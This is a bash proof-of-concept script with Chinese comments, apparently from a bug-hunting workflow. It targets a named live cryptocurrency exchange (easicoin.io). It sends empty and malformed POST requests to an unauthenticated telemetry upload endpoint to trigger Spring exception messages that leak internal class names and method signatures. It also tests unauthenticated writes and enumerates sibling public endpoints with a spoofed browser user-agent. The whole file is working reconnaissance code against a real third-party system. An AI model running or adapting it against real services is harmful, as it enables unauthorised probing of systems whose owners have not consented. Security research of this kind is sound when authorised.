#!/usr/bin/env bash
# 交易所 /mapi 公共埋点上传接口：未捕获 Spring 异常回显控制器全限定类名 + 方法签名
# 配套 finding：easicoin.io（task#18 / finding_id=175），已实测 verified。
# 用法：bash track_upload_fqcn_leak.sh https://www.easicoin.io
set -u

H="${1:?usage: $0 https://<host>}"
UA="${ARTEX_UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
EP="$H/mapi/app-devops/public/v1/track/upload"
CURL=(curl -sS --noproxy '*' -A "$UA" --max-time 20)

echo "[*] target : $EP"

echo "[1] 空 body + application/json  -> 期望 code 33309999 + FQCN"
R1=$("${CURL[@]}" -X POST "$EP" -H 'Content-Type: application/json' --data-binary '')
echo "    $R1"
if printf '%s' "$R1" | grep -qE 'Required request body is missing|Failed to read request'; then
  if printf '%s' "$R1" | grep -qE '[a-zA-Z_$][a-zA-Z0-9_$]*(\.[a-zA-Z0-9_$]+)+Controller\.[a-zA-Z0-9_]+\('; then
    echo "    [+] HIT: 内部包名 + 控制器类名 + 方法签名泄露"
  else
    echo "    [~] 有 Spring 异常原文但未见 FQCN（可能已脱敏，截图留证）"
  fi
else
  echo "    [-] 未触发 Spring 缺体异常"
fi

echo "[2] multipart 分支（另一条异常路径，可能带出更多参数名）"
R2=$("${CURL[@]}" -X POST "$EP" -F 'x=1')
echo "    $R2"

echo "[3] 正常 JSON 对照（零凭据也可写 => 说明该接口本就不做鉴权）"
R3=$("${CURL[@]}" -X POST "$EP" -H 'Content-Type: application/json' --data-binary '{"a":"hello"}')
echo "    $R3"

echo "[4] 同族 public 前缀路径四连（存在性 + 异常回显）"
for p in track/upload track/report event/upload event/report log/report adstat/upload; do
  out=$("${CURL[@]}" -o /tmp/tu.$$ -w '%{http_code}' \
        -X POST "$H/mapi/app-devops/public/v1/$p" -H 'Content-Type: application/json' --data-binary '')
  hit=$(grep -oE 'code":[0-9]+|Controller\.[a-zA-Z0-9_]+' /tmp/tu.$$ 2>/dev/null | head -2 | tr '\n' ' ')
  printf '    %-18s http=%s %s\n' "$p" "$out" "$hit"
done
rm -f /tmp/tu.$$

echo
echo "[i] 判据：响应含 'Required request body is missing: <修饰符> <包>.<类>Result<...> <包>.<类>Controller.<方法>(<参数类型列表>) throws ...' 即成立"
echo "[i] 无代理之外的最大坑：body 必须是真正的 0 长度，传 \"\" （两个引号）不会触发 missing body"